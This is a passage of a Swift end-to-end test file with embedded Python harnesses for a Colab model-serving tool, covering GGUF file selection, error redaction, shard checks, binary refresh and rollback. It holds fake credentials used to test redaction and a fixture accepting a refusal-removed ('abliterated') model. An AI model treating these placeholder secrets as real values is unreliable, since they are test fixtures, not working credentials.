            assert ns["SELECTED_MMPROJ"] == "vision/mmproj-GLM-5.3-Flash-F16.gguf", ns["SELECTED_MMPROJ"]
            assert ns["SELECTED_QUANT"] == "IQ1_S", ns["SELECTED_QUANT"]

            # 2. Custom unnamed stems with budget: picks largest fitting stem; when all exceed budget, picks smallest stem
            custom_tree = [
                {"type": "file", "path": "Custom-Small.gguf", "lfs": {"size": int(50.0 * GIB)}},
                {"type": "file", "path": "Custom-Mid.gguf", "lfs": {"size": int(78.0 * GIB)}},
                {"type": "file", "path": "Custom-Huge.gguf", "lfs": {"size": int(110.0 * GIB)}},
            ]
            ns["urllib"].request.urlopen = lambda req, timeout=30: FakeResp(custom_tree)
            f_fit, _, _ = ns["_pick_gguf_files"]("org/Custom-GGUF", None, "auto", 82.0, allow_budget_downgrade=True)
            assert f_fit == ["Custom-Mid.gguf"], f"Expected largest fitting custom stem, got {f_fit}"
            f_over, _, _ = ns["_pick_gguf_files"]("org/Custom-GGUF", None, "auto", 20.0, allow_budget_downgrade=True)
            assert f_over == ["Custom-Small.gguf"], f"Expected smallest stem when all exceed budget, got {f_over}"

            # 3. Anti-false-positive: abliterated full model is NOT filtered out
            ablit_tree = [
                {"type": "file", "path": "refusal-direction/dir.gguf", "lfs": {"size": 8 * MIB}},
                {"type": "file", "path": "GLM-5.3-Flash-abliterated-Q4_K_M.gguf", "lfs": {"size": int(18.0 * GIB)}},
            ]
            ns["urllib"].request.urlopen = lambda req, timeout=30: FakeResp(ablit_tree)
            f_ablit, _, _ = ns["_pick_gguf_files"]("org/Ablit-GGUF", None, "auto", 24.0, allow_budget_downgrade=True)
            assert f_ablit == ["GLM-5.3-Flash-abliterated-Q4_K_M.gguf"], f_ablit

            # 3b. Carbon P1: Explicit quant same-bitwidth alias matching & zero silent cross-tier upgrade/downgrade
            alias_tree = [
                {"type": "file", "path": "Model-UD-Q8_K_XL.gguf", "lfs": {"size": int(36.0 * GIB)}},
                {"type": "file", "path": "Model-UD-Q4_K_XL.gguf", "lfs": {"size": int(20.0 * GIB)}},
                {"type": "file", "path": "Model-IQ1_S.gguf", "lfs": {"size": int(9.0 * GIB)}},
            ]
            ns["urllib"].request.urlopen = lambda req, timeout=30: FakeResp(alias_tree)
            # Explicit Q4_K_M on A100 (69 GiB budget) MUST hit UD-Q4_K_XL (20 GiB), NEVER upgrade to UD-Q8_K_XL (36 GiB)
            f_q4_a100, _, _ = ns["_pick_gguf_files"]("unsloth/Alias-GGUF", None, "Q4_K_M", 69.0, allow_budget_downgrade=False)
            assert f_q4_a100 == ["Model-UD-Q4_K_XL.gguf"], f"Explicit Q4_K_M must match same-bitwidth alias UD-Q4_K_XL, got {f_q4_a100}"
            # Explicit Q8_0 on L4 (17.5 GiB budget) MUST hit UD-Q8_K_XL (36 GiB), NEVER silently downgrade to IQ1_S (9 GiB)
            f_q8_l4, _, _ = ns["_pick_gguf_files"]("unsloth/Alias-GGUF", None, "Q8_0", 17.5, allow_budget_downgrade=False)
            assert f_q8_l4 == ["Model-UD-Q8_K_XL.gguf"], f"Explicit Q8_0 must NEVER silently downgrade to IQ1_S, got {f_q8_l4}"
        finally:
            ns["urllib"].request.urlopen = orig_urlopen

        # 4. Expanded OOM keywords & 600-char _sanitize_err_detail + _extract_workload_error_summary
        for phrase in (
            "not enough memory",
            "insufficient memory",
            "CUDA_ERROR_OUT_OF_MEMORY",
            "VK_ERROR_OUT_OF_DEVICE_MEMORY",
            "failed to allocate buffer",
        ):
            assert ns["_is_oom_failure"](1, phrase) is True, f"OOM marker missed: {phrase}"
        assert ns["_is_oom_failure"](1, "unknown model architecture: 'glm5-next'") is False

        long_detail = "A" * 520
        assert len(ns["_sanitize_err_detail"](long_detail)) == 520
        assert len(ns["_sanitize_err_detail"]("B" * 900)) == 600

        # 5. Carbon P1: Deep redaction (nested _himalaya_env list/tuple, os.environ proxy/token, AWS presigned URLs, Bearer, hf_) + 0o600 workload.json
        ns["_himalaya_env"] = {
            "HF_TOKEN": "hf_RealTokenValue998877",
            "EXTRA_LLAMA_ARGS": ["--api-key", "extra_llama_secret_arg_42"],
        }
        os.environ["HTTPS_PROXY"] = "http://proxyuser:proxypass_secret_99@127.0.0.1:7897"
        raw_leak = (
            "download failed https://s3.amazonaws.com/hf/model.gguf?X-Amz-Signature=deadbeef987654321"
            "&X-Amz-Security-Token=aws_sec_tok_xyz&X-Amz-Credential=AKIASECRETKEY "
            "via http://alice:superpass123@127.0.0.1:8080 "
            "Authorization: Bearer bearer_tok_secret_777 "
            "token=hf_DirectLeak123456 arg=extra_llama_secret_arg_42 "
            "proxy=http://proxyuser:proxypass_secret_99@127.0.0.1:7897"
        )
        redacted_py = ns["_sanitize_err_detail"](raw_leak, limit=1200)
        for forbidden in (
            "deadbeef987654321", "aws_sec_tok_xyz", "AKIASECRETKEY",
            "alice:superpass123", "bearer_tok_secret_777", "hf_DirectLeak123456",
            "extra_llama_secret_arg_42", "proxypass_secret_99",
        ):
            assert forbidden not in redacted_py, f"Secret leaked in _sanitize_err_detail: {forbidden} in {redacted_py}"

        perm_file = os.path.join(os.path.dirname(sys.argv[1]), "workload_perm_check.json")
        ns["_atomic_write_json"](perm_file, {"phase": "failed", "error": "ok"})
        mode = os.stat(perm_file).st_mode & 0o777
        assert mode == 0o600, f"Expected 0o600 on _atomic_write_json output, got {oct(mode)}"

        sample_log = "\\n".join([f"llm_load_tensors: layer {i} loaded" for i in range(35)]) + "\\n" + (
            "llama_model_load: error loading model architecture: unknown model architecture: 'glm5-next'\\n"
            "srv load_model: failed to load model\\n"
        )
        summary = ns["_extract_workload_error_summary"](sample_log)
        assert "unknown model architecture: 'glm5-next'" in summary, summary
        assert "failed to load model" in summary, summary
        assert "layer 0" not in summary, summary

        print("GLM53_MAYA_AND_ERRORS_OK")
        """

        let res = await AsyncProcessRunner.run(
            executable: py,
            arguments: ["-c", harness, scriptFile.path],
            environment: ["HIMALAYA_TEST_SANDBOX": "1", "PATH": "/usr/bin:/bin"],
            timeout: .seconds(20)
        )
        #expect(res.exitCode == 0, "stderr: \(res.stderr)\nstdout: \(res.stdout)")
        #expect(res.stdout.contains("GLM53_MAYA_AND_ERRORS_OK"))

        // Swift parseStructuredWorkloadError & ComputeDiagnosticBundleFormatter redact AWS presigned URLs, Bearer & hf_ tokens
        let longArchErr = String(repeating: "ctx ", count: 60)
            + "unknown model architecture: 'glm5-next' "
            + "https://s3.amazonaws.com/f.gguf?X-Amz-Signature=aws_sig_secret_99&X-Amz-Security-Token=aws_tok_secret_88&X-Amz-Credential=AKIA_CRED_77&sig=short_sig_66 "
            + "hf_secretToken99887766"
        let parsed = try #require(ColabCLIRunner.parseStructuredWorkloadError(
            stdout: "",
            stderr: "HIMALAYA_WORKLOAD_ERR:workload_exited_early | \(longArchErr)\n",
            extraSecrets: ["hf_secretToken99887766"]
        ))
        #expect(parsed.code == "workload_exited_early")
        let detail = try #require(parsed.detail)
        #expect(detail.count > 240 && detail.count <= 600)
        #expect(detail.contains("unknown model architecture: 'glm5-next'"))
        #expect(!detail.contains("hf_secretToken99887766"))
        #expect(!detail.contains("aws_sig_secret_99"))
        #expect(!detail.contains("aws_tok_secret_88"))
        #expect(!detail.contains("AKIA_CRED_77"))
        #expect(!detail.contains("short_sig_66"))
    }

    @Test("Shuttle E2E 09b. Incomplete split-GGUF shards are rejected before download/stop and _extract_workload_error_summary preserves root cause ahead of generic llama-server wrappers")
    func incompleteSplitGGUFGuardrailAndRootCauseErrorSummary() async throws {
        let dir = try makeTempDir("incomplete-gguf-guard")
        defer { try? FileManager.default.removeItem(at: dir) }

        let py = try python3URL()
        var cfg = ComputeDraftConfig.defaultConfig(for: .llm)
        cfg.customModelRepoID = "peasantsmith/DeepSeek-V4.1-Flash-1214-Maya-GGUF"
        cfg.quantization = .q4_K_M
        cfg.localPort = 8000

        let scriptSrc = ColabCLIRunner.buildRemoteWorkloadScript(
            prelude: "_himalaya_env = {}",
            config: cfg,
            maxRunMinutes: 120,
            measuredVRAMGB: 95.6,
            preserveWatchdogDeadline: false
        )
        let scriptFile = dir.appendingPathComponent("swapd_incomplete.py")
        try AtomicFileStore.writeAtomically(Data(scriptSrc.utf8), to: scriptFile, permissions: 0o600)

        let harness = """
        import ast, json, os, re, sys, urllib.request

        src = open(sys.argv[1], "r", encoding="utf-8").read()
        tree = ast.parse(src, filename="<swapd-incomplete>")
        body_no_main = [n for n in tree.body if not isinstance(n, ast.If)]
        ns = {"__name__": "swapd_incomplete_sandbox"}
        exec(compile(ast.Module(body=body_no_main, type_ignores=[]), "<swapd-incomplete>", "exec"), ns, ns)

        GIB = 1_073_741_824
        class FakeResp:
            def __init__(self, payload): self._d = json.dumps(payload).encode("utf-8")
            def read(self): return self._d
            def __enter__(self): return self
            def __exit__(self, *a): return False

        # 1. Real peasantsmith/DeepSeek-V4.1-Flash-1214-Maya-GGUF layout + unsloth DSpark speculative drafter sidecar:
        # Maya-S has ONLY 00001-of-00004 (44.24 GiB); Maya-XS has complete 00001..00005 (259.02 GiB).
        ds_maya_tree = [
            {"type": "file", "path": "dspark-DeepSeek-V4.1-Flash-1214-Q8_0.gguf", "lfs": {"size": int(7.43 * GIB)}},
            {"type": "file", "path": "dspark/dspark-DeepSeek-V4.1-Flash-1214-BF16.gguf", "lfs": {"size": int(7.92 * GIB)}},
            {"type": "file", "path": "DeepSeek-V4.1-Flash-1214-DSpark.gguf", "lfs": {"size": int(7.92 * GIB)}},
            {"type": "file", "path": "Maya-S/DeepSeek-V4.1-Flash-1214-Maya-S-IQ2_XXS-00001-of-00004.gguf", "lfs": {"size": 47_502_366_464}},
            {"type": "file", "path": "Maya-XS/DeepSeek-V4.1-Flash-1214-Maya-XS-IQ1_S-00001-of-00005.gguf", "lfs": {"size": 47_592_530_496}},
            {"type": "file", "path": "Maya-XS/DeepSeek-V4.1-Flash-1214-Maya-XS-IQ1_S-00002-of-00005.gguf", "lfs": {"size": 47_886_741_408}},
            {"type": "file", "path": "Maya-XS/DeepSeek-V4.1-Flash-1214-Maya-XS-IQ1_S-00003-of-00005.gguf", "lfs": {"size": 21_359_426_432}},
            {"type": "file", "path": "Maya-XS/DeepSeek-V4.1-Flash-1214-Maya-XS-IQ1_S-00004-of-00005.gguf", "lfs": {"size": 80_641_295_472}},
            {"type": "file", "path": "Maya-XS/DeepSeek-V4.1-Flash-1214-Maya-XS-IQ1_S-00005-of-00005.gguf", "lfs": {"size": 80_643_503_412}},
        ]
        orig_urlopen = ns["urllib"].request.urlopen
        ns["urllib"].request.urlopen = lambda req, timeout=30: FakeResp(ds_maya_tree)
        try:
            for quant_pref, allow_down in (("Q4_K_M", False), ("auto", True)):
                picked, total, _ = ns["_pick_gguf_files"](
                    "peasantsmith/DeepSeek-V4.1-Flash-1214-Maya-GGUF", None, quant_pref, 82.0, allow_budget_downgrade=allow_down
                )
                assert len(picked) == 5 and all("Maya-XS" in p for p in picked), f"Incomplete Maya-S leaked ({quant_pref}): {picked}"
                assert total > 250 * GIB, total

            # 2. All-incomplete repo MUST fail fast with incomplete_gguf_shards BEFORE any download
            only_incomplete = [
                {"type": "file", "path": "Maya-S/DeepSeek-V4.1-Flash-1214-Maya-S-IQ2_XXS-00001-of-00004.gguf", "lfs": {"size": 47_502_366_464}},
            ]
            ns["urllib"].request.urlopen = lambda req, timeout=30: FakeResp(only_incomplete)
            try:
                ns["_pick_gguf_files"]("peasantsmith/Incomplete-Only-GGUF", None, "Q4_K_M", 82.0, allow_budget_downgrade=False)
                raise AssertionError("Expected RuntimeError('incomplete_gguf_shards:...')")
            except RuntimeError as exc:
                msg = str(exc)
                assert msg.startswith("incomplete_gguf_shards:"), msg
                assert "1/4 shards" in msg, msg
                code, _ = ns["_classify_exception_code"](exc)
                assert code == "incomplete_gguf_shards", code
        finally:
            ns["urllib"].request.urlopen = orig_urlopen

        # 3. _start_recipe header defense-in-depth: renamed single GGUF whose header declares split.count=4 fails BEFORE download/stop
        dl_called = []
        stop_called = []
        os.environ["HIMALAYA_MODELS_DIR"] = os.path.join(os.path.dirname(sys.argv[1]), "models")
        os.environ["HIMALAYA_LLAMA_BIN_ROOT"] = os.path.join(os.path.dirname(sys.argv[1]), "llama-bin")
        ns["_install_prebuilt_llama"] = lambda *a, **kw: "/tmp/unused-bin"
        ns["_pick_gguf_files"] = lambda *a, **kw: (["renamed-single.gguf"], 44 * GIB, {"renamed-single.gguf": 44 * GIB})
        ns["_read_gguf_header"] = lambda *a, **kw: {"general.architecture": "deepseek41", "split.no": 0, "split.count": 4}
        ns["_download_gguf_files"] = lambda *a, **kw: dl_called.append(1)
        ns["_stop_old_and_prepare_start"] = lambda *a, **kw: stop_called.append(1)
        try:
            ns["_start_recipe"]()
            raise AssertionError("Expected _start_recipe to reject header split.count=4 with len(files)=1")
        except RuntimeError as exc:
            assert "incomplete_gguf_shards:" in str(exc) and "1/4 shards" in str(exc), str(exc)
        assert not dl_called, "Must fail before downloading"
        assert not stop_called, "Must fail before stopping live server"

        # 4. _extract_workload_error_summary MUST preserve root cause ahead of 4 long generic llama-server wrappers
        long_path = "/content/models/Maya-S/DeepSeek-V4.1-Flash-1214-Maya-S-IQ2_XXS-00001-of-00004.gguf"
        missing_path = "/content/models/Maya-S/DeepSeek-V4.1-Flash-1214-Maya-S-IQ2_XXS-00002-of-00004.gguf"
        crash_log = "\\n".join([
            f"0.00.151.740 E gguf_init_from_file_impl: failed to open GGUF file '{missing_path}' (No such file or directory)",
            "0.00.151.748 E llama_model_load_from_file_impl: failed to load model",
            f"0.00.151.751 E cmn common_init_: failed to load model '{long_path}'",
            f"0.00.151.754 E srv load_model: failed to load model, '{long_path}'",
            "0.00.152.355 E srv server_run_i: exiting due to model loading error",
        ])
        summary = ns["_extract_workload_error_summary"](crash_log, limit=500)
        assert "00002-of-00004.gguf" in summary and "No such file or directory" in summary, f"Root cause dropped: {summary}"
        assert len(summary) <= 500, len(summary)

        print("INCOMPLETE_SHARD_AND_SUMMARY_OK")
        """

        let res = await AsyncProcessRunner.run(
            executable: py,
            arguments: ["-c", harness, scriptFile.path],
            environment: ["HIMALAYA_TEST_SANDBOX": "1", "PATH": "/usr/bin:/bin"],
            timeout: .seconds(20)
        )
        #expect(res.exitCode == 0, "stderr: \(res.stderr)\nstdout: \(res.stdout)")
        #expect(res.stdout.contains("INCOMPLETE_SHARD_AND_SUMMARY_OK"))

        // Swift classifyBootstrapFailure maps incomplete_gguf_shards distinctly (not hf_not_found_404)
        let classified = ColabCLIRunner.classifyBootstrapFailure(
            stdout: "",
            stderr: "RuntimeError: incomplete_gguf_shards:Maya-S/Model (1/4 shards)\nTraceback (most recent call last):\n",
            exitCode: 1
        )
        if case .backendFailure(let code) = classified {
            #expect(code.hasPrefix("incomplete_gguf_shards"))
        } else {
            Issue.record("Expected backendFailure(incomplete_gguf_shards), got \(classified)")
        }
    }

    @Test("Shuttle E2E 10. Old llama-server unknown architecture triggers single-shot force_refresh=True recovery, preserves old bindir, logs full error to workload.json, and rolls back cleanly on persistent failure")
    func llamaServerAdaptiveSingleShotForceRefreshAndRollback() async throws {
        let dir = try makeTempDir("llama-refresh")
        defer { try? FileManager.default.removeItem(at: dir) }

        let py = try python3URL()
        var cfg = ComputeDraftConfig.defaultConfig(for: .llm)
        cfg.localPort = 8000
        let scriptSrc = ColabCLIRunner.buildRemoteWorkloadScript(
            prelude: "_himalaya_env = {}",
            config: cfg,
            maxRunMinutes: 120,
            measuredVRAMGB: 24.0,
            preserveWatchdogDeadline: false
        )
        let scriptFile = dir.appendingPathComponent("swapd_refresh.py")
        try AtomicFileStore.writeAtomically(Data(scriptSrc.utf8), to: scriptFile, permissions: 0o600)

        let harness = """
        import ast, http.server, json, os, signal, socket, subprocess, sys, tarfile, threading, time

        src = open(sys.argv[1], "r", encoding="utf-8").read()
        work_dir = sys.argv[2]
        tree = ast.parse(src, filename="<swapd-refresh>")
        body_no_main = [n for n in tree.body if not isinstance(n, ast.If)]
        ns = {"__name__": "swapd_refresh_sandbox"}
        exec(compile(ast.Module(body=body_no_main, type_ignores=[]), "<swapd-refresh>", "exec"), ns, ns)

        _claimed_ports = set()

        def pick_free_port():
            import random
            # Dedicated band (14_000..<20_000) disjoint from ColabPipelineE2ETests (20_000..<32_000),
            # ColabInfraContractTests (32_000..<48_000), and macOS ephemeral ports (49152..65535).
            band_base, band_size = 14000, 6000
            start = random.randrange(band_size)
            for step in range(512):
                cand = band_base + ((start + step) % band_size)
                if cand in _claimed_ports:
                    continue
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                try:
                    s.bind(("127.0.0.1", cand))
                    s.listen(1)
                    _claimed_ports.add(cand)
                    return cand
                except OSError:
                    continue
                finally:
                    s.close()
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.bind(("127.0.0.1", 0))
            p = s.getsockname()[1]
            s.close()
            return p

        def write_fake_llama(bin_dir, mode):
            os.makedirs(bin_dir, exist_ok=True)
            bin_path = os.path.join(bin_dir, "llama-server")
            code = f'''#!{sys.executable}
        import http.server, json, os, signal, sys
        args = sys.argv[1:]
        if "--list-devices" in args:
            print("Available devices:")
            print("  CUDA0: Mock GPU (24576 MiB)")
            sys.exit(0)
        if "--help" in args:
            print("usage: llama-server -ctk -ctv --spec-type")
            sys.exit(0)
        mode = {mode!r}
        if mode == "fail_arch":
            print("llama_model_load: error loading model: error loading model architecture: unknown model architecture: 'glm5-next'", file=sys.stderr)
            print("srv load_model: failed to load model", file=sys.stderr)
            sys.stderr.flush()
            sys.exit(1)
        port = int(args[args.index("--port") + 1])
        alias = args[args.index("--alias") + 1]
        signal.pthread_sigmask(signal.SIG_UNBLOCK, {{signal.SIGTERM}})
        class H(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a): pass
            def do_GET(self):
                if self.path == "/health":
                    self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
                elif self.path == "/v1/models":
                    b = json.dumps({{"data": [{{"id": alias}}]}}).encode()
                    self.send_response(200); self.send_header("Content-Type", "application/json"); self.send_header("Content-Length", str(len(b))); self.end_headers(); self.wfile.write(b)
                elif self.path == "/props":
                    b = json.dumps({{"default_generation_settings": {{"n_ctx": 32768}}}}).encode()
                    self.send_response(200); self.send_header("Content-Type", "application/json"); self.send_header("Content-Length", str(len(b))); self.end_headers(); self.wfile.write(b)
                else:
                    self.send_response(404); self.end_headers()
            def do_POST(self):
                ln = int(self.headers.get("Content-Length") or 0)
                if ln: self.rfile.read(ln)
                b = json.dumps({{"choices": [{{"message": {{"content": "ok"}}}}], "timings": {{"predicted_per_second": 72.5}}}}).encode()
                self.send_response(200); self.send_header("Content-Type", "application/json"); self.send_header("Content-Length", str(len(b))); self.end_headers(); self.wfile.write(b)
        srv = http.server.ThreadingHTTPServer(("127.0.0.1", port), H)
        signal.signal(signal.SIGTERM, lambda _s, _f: os._exit(0))
        srv.serve_forever()
        '''
            with open(bin_path, "w", encoding="utf-8") as fh:
                fh.write(code + "\\n")
            os.chmod(bin_path, 0o755)
            open(os.path.join(bin_dir, ".himalaya-llama.ready"), "w", encoding="utf-8").write("ready\\n")
            return bin_path

        # --- Part A: Direct _install_prebuilt_llama(force_refresh=True) preserves old bindir & extracts new release ---
        direct_root = os.path.join(work_dir, "direct-bin")
        old_dir_direct = os.path.join(direct_root, "release-b13046")
        write_fake_llama(old_dir_direct, "fail_arch")
        assert ns["_install_prebuilt_llama"](direct_root, force_refresh=False) == old_dir_direct

        # Build a real tar.gz archive for b13190 and intercept curl in subprocess.run
        stage_dir = os.path.join(work_dir, "stage-b13190")
        os.makedirs(stage_dir, exist_ok=True)
        staged_bin = os.path.join(stage_dir, "llama-server")
        open(staged_bin, "w", encoding="utf-8").write("#!/bin/sh\\necho new\\n")
        os.chmod(staged_bin, 0o755)
        tar_path = os.path.join(work_dir, "llama-b13190.tar.gz")
        with tarfile.open(tar_path, "w:gz") as tf:
            tf.add(staged_bin, arcname="llama-server")

        orig_discover = ns["_discover_llama_release_candidates"]
        orig_sub_run = ns["subprocess"].run
        ns["_discover_llama_release_candidates"] = lambda: [("b13190", [("llama-b13190.tar.gz", "https://example.invalid/llama-b13190.tar.gz")])]
        def fake_curl_run(cmd, *a, **kw):
            if cmd and cmd[0] == "curl":
                dst = cmd[cmd.index("-o") + 1]
                import shutil as _sh
                _sh.copy2(tar_path, dst)
                return type("R", (), {"returncode": 0, "stdout": "", "stderr": ""})()
            return orig_sub_run(cmd, *a, **kw)
        ns["subprocess"].run = fake_curl_run
        try:
            refreshed_dir = ns["_install_prebuilt_llama"](direct_root, force_refresh=True)
            assert refreshed_dir == os.path.join(direct_root, "release-b13190"), refreshed_dir
            assert os.path.isfile(os.path.join(old_dir_direct, "llama-server")), "Old bindir MUST NOT be deleted on force_refresh!"
            assert ns["_find_llama_bindir"](direct_root) == refreshed_dir, "Highest release tag should win on subsequent reuse"
        finally:
            ns["_discover_llama_release_candidates"] = orig_discover
            ns["subprocess"].run = orig_sub_run

        # Common sandbox state wiring for Parts B & C
        state_dir = os.path.join(work_dir, "state")
        models_dir = os.path.join(work_dir, "models")
        os.makedirs(os.path.join(state_dir, "logs"), exist_ok=True)
        os.makedirs(models_dir, exist_ok=True)
        open(os.path.join(models_dir, "glm5-next.gguf"), "wb").write(b"GGUF" + b"\\x00" * 1020)
        os.environ["HIMALAYA_MODELS_DIR"] = models_dir

        ns["STATE_DIR"] = state_dir
        ns["LOGS_DIR"] = os.path.join(state_dir, "logs")
        ns["SWAP_LOCK_FILE"] = os.path.join(state_dir, "swap.lock")
        ns["SWAP_EPOCH_FILE"] = os.path.join(state_dir, "swap.epoch")
        ns["SWAP_CANCEL_FILE"] = os.path.join(state_dir, "swap.cancel")
        ns["WORKLOAD_JSON_FILE"] = os.path.join(state_dir, "workload.json")
        ns["PREV_SPEC_FILE"] = os.path.join(state_dir, "prev_spec.json")
        ns["WORKLOAD_PID_FILE"] = os.path.join(state_dir, "workload.pid")
        ns["WORKLOAD_READY_FILE"] = os.path.join(state_dir, "workload.ready")
        ns["WORKLOAD_LOG_FILE"] = os.path.join(state_dir, "workload.log")
        ns["STOP_WAIT_TIMEOUT_S"] = 5.0
        ns["_probe_remote_vram_and_tune"] = lambda: None
        ns["_install_watchdog"] = lambda: None
        ns["_verify_gpu_vram_loaded"] = lambda _b: None
        ns["_pick_gguf_files"] = lambda *a, **kw: (["glm5-next.gguf"], 1024, {"glm5-next.gguf": 1024})
        ns["_read_gguf_header"] = lambda *a, **kw: {}
        ns["_compute_gguf_transfer_state"] = lambda *a, **kw: (1024, 0, False)
        ns["_run_dl_with_progress"] = lambda *a, **kw: None
        ns["_MEASURED_VRAM_GB"] = 24.0

        # --- Part B: Old binary fails with unknown model architecture -> single force_refresh=True installs working new binary -> succeeds ---
        bin_root_b = os.path.join(work_dir, "bin-b")
        old_b = os.path.join(bin_root_b, "release-b13046")
        new_b = os.path.join(bin_root_b, "release-b13190")
        write_fake_llama(old_b, "fail_arch")
        os.environ["HIMALAYA_LLAMA_BIN_ROOT"] = bin_root_b
        install_calls_b = []
        def fake_install_b(root, force_refresh=False):
            install_calls_b.append(bool(force_refresh))
            if not force_refresh:
                return old_b
            write_fake_llama(new_b, "serve")
            return new_b
        ns["_install_prebuilt_llama"] = fake_install_b
        port_b = pick_free_port()
        ns["PORT"] = port_b
        ns["MODEL_ALIAS"] = "himalaya-glm5-next"
        ns["_OLD_SERVER_STOPPED"] = False
        ns["_RECIPE_HANDLED_READY"] = False
        ns["_LAST_FAILED_PROC"] = None
        ns["_PREV_SERVING_SPEC"] = None
        open(ns["SWAP_EPOCH_FILE"], "w", encoding="utf-8").write("2\\n")
        rc_b = ns["_main"](["--daemon", "--epoch", "2"])
        wl_b = json.load(open(ns["WORKLOAD_JSON_FILE"], "r", encoding="utf-8"))
        try:
            assert rc_b == 0, f"Expected adaptive refresh recovery to succeed, got rc={rc_b}, wl={wl_b}"
            assert install_calls_b == [False, True], f"Expected exactly 1 force_refresh=True call, got {install_calls_b}"
            assert wl_b["phase"] == "ready", wl_b
            assert wl_b["serving"]["cmd"][0] == os.path.join(new_b, "llama-server"), wl_b["serving"]
            assert os.path.isfile(os.path.join(old_b, "llama-server")), "Old bindir must remain intact"
            assert ns["_verify_llm_models_alias"](port_b, "himalaya-glm5-next")
        finally:
            srv_b = wl_b.get("serving") if isinstance(wl_b.get("serving"), dict) else {}
            if srv_b.get("pid"):
                ns["_stop_process_group_verified"](srv_b["pid"], pgid=srv_b.get("pgid"), port=port_b, grace_s=0.5, wait_timeout_s=3.0, check_gpu_mem=False)

        # --- Part C: Both old and refreshed binaries fail with unknown model architecture -> refreshes strictly ONCE, writes full error detail to workload.json, and rolls back to live v1 server ---
        bin_root_c = os.path.join(work_dir, "bin-c")
        prev_ok_dir = os.path.join(bin_root_c, "prev-v1")
        old_c = os.path.join(bin_root_c, "release-b13046")
        new_c = os.path.join(bin_root_c, "release-b13190")
        prev_bin = write_fake_llama(prev_ok_dir, "serve")
        write_fake_llama(old_c, "fail_arch")
        os.environ["HIMALAYA_LLAMA_BIN_ROOT"] = bin_root_c

        port_c = pick_free_port()
        v1_cmd = [prev_bin, "--host", "127.0.0.1", "--port", str(port_c), "--alias", "alias-v1"]
        ns["_MY_EPOCH"] = 2
        v1_proc = ns["_spawn_logged_proc"](v1_cmd)
        open(ns["WORKLOAD_PID_FILE"], "w", encoding="utf-8").write(f"{v1_proc.pid}\\n")
        dl = time.monotonic() + 5.0
        while time.monotonic() < dl:
            if ns["_verify_llm_models_alias"](port_c, "alias-v1"): break
            time.sleep(0.05)
        assert ns["_verify_llm_models_alias"](port_c, "alias-v1"), "v1 mock server failed to start"
        v1_serving = {
            "recipe": "llm", "repo": "org/v1", "quant": "Q4_K_M", "alias": "alias-v1",
            "pid": v1_proc.pid, "pgid": os.getpgid(v1_proc.pid), "starttime": ns["_read_proc_starttime"](v1_proc.pid),
            "port": port_c, "cmd": v1_cmd, "cwd": None, "env_ld_library_path": None,
        }
        ns["_write_workload_state"]("ready", stage="healthChecking", progress=1.0, serving=v1_serving)

        install_calls_c = []
        def fake_install_c(root, force_refresh=False):
            install_calls_c.append(bool(force_refresh))
            if not force_refresh:
                return old_c
            write_fake_llama(new_c, "fail_arch")
            return new_c
        ns["_install_prebuilt_llama"] = fake_install_c
        ns["PORT"] = port_c
        ns["MODEL_ALIAS"] = "alias-glm5-next-fail"
        ns["_OLD_SERVER_STOPPED"] = False
        ns["_RECIPE_HANDLED_READY"] = False
        ns["_LAST_FAILED_PROC"] = None
        ns["_PREV_SERVING_SPEC"] = None
        open(ns["SWAP_EPOCH_FILE"], "w", encoding="utf-8").write("3\\n")
        rc_c = ns["_main"](["--daemon", "--epoch", "3"])
        wl_c = json.load(open(ns["WORKLOAD_JSON_FILE"], "r", encoding="utf-8"))
        try:
            assert rc_c == 1, f"Expected persistent failure to return 1, got {rc_c}"
            assert install_calls_c == [False, True], f"Persistent failure MUST refresh strictly ONCE, got {install_calls_c}"
            assert wl_c["phase"] == "failed", wl_c
            assert wl_c["rolled_back"] is True, f"Expected automatic rollback, got {wl_c}"
            assert wl_c["serving"]["alias"] == "alias-v1", wl_c
            err_msg = wl_c.get("error") or ""
            assert "workload_exited_early" in err_msg, err_msg
            assert "unknown model architecture: 'glm5-next'" in err_msg, f"Error detail missing root cause: {err_msg}"
            assert ns["_verify_llm_models_alias"](port_c, "alias-v1"), "Rolled-back v1 server must be live!"
        finally:
            srv_c = wl_c.get("serving") if isinstance(wl_c.get("serving"), dict) else {}
            if srv_c.get("pid"):
                ns["_stop_process_group_verified"](srv_c["pid"], pgid=srv_c.get("pgid"), port=port_c, grace_s=0.5, wait_timeout_s=3.0, check_gpu_mem=False)

        print("LLAMA_ADAPTIVE_REFRESH_AND_ROLLBACK_OK")
        """

        let res = await AsyncProcessRunner.run(
            executable: py,
            arguments: ["-c", harness, scriptFile.path, dir.path],
            environment: ["HIMALAYA_TEST_SANDBOX": "1", "PATH": "/usr/bin:/bin"],
            timeout: .seconds(35)
        )
        #expect(res.exitCode == 0, "stderr: \(res.stderr)\nstdout: \(res.stdout)")
        #expect(res.stdout.contains("LLAMA_ADAPTIVE_REFRESH_AND_ROLLBACK_OK"))
    }

    // MARK: - 11. CF-2 QUIC -> HTTP/2 Fallback & remote_port State/Bridge Parity

    @Test("Shuttle E2E 11. CF-2: openCloudflareExposure waits for Registered tunnel connection, falls back from blocked QUIC Attempt 1 to --protocol http2 Attempt 2, and records remote_port for shuttle inspect")
    func cloudflareExposureQUICToHTTP2FallbackAndRemotePortParity() async throws {
        let dir = try makeTempDir("cf-quic-http2-e2e")
        defer { try? FileManager.default.removeItem(at: dir) }

        let py = try python3URL()
        let binDir = dir.appendingPathComponent("bin", isDirectory: true)
        let siteDir = dir.appendingPathComponent("site", isDirectory: true)
        let appSupportDir = dir.appendingPathComponent("app-support", isDirectory: true)
        let homeDir = dir.appendingPathComponent("home", isDirectory: true)
        let stateDir = dir.appendingPathComponent("himalaya-state", isDirectory: true)
        let cfStateFile = dir.appendingPathComponent("himalaya-cloudflare.json")
        let cfPidFile = dir.appendingPathComponent("himalaya-cloudflared.pid")
        let cfLogFile = dir.appendingPathComponent("himalaya-cloudflared.log")
        let attempt1PidFile = dir.appendingPathComponent("attempt1.pid")
        let keyringFile = dir.appendingPathComponent("keyring.json")

        for u in [binDir, siteDir, appSupportDir, homeDir, stateDir] {
            try FileManager.default.createDirectory(at: u, withIntermediateDirectories: true)
        }
        try installFakeKeyringModule(in: siteDir)
        let tokenJSON = #"{"token":"acc-cf2","refresh_token":"rt-cf2","client_id":"cid"}"#
        try AtomicFileStore.writeAtomically(
            try JSONEncoder().encode([
                "google-colab-cli::oauth_token": tokenJSON,
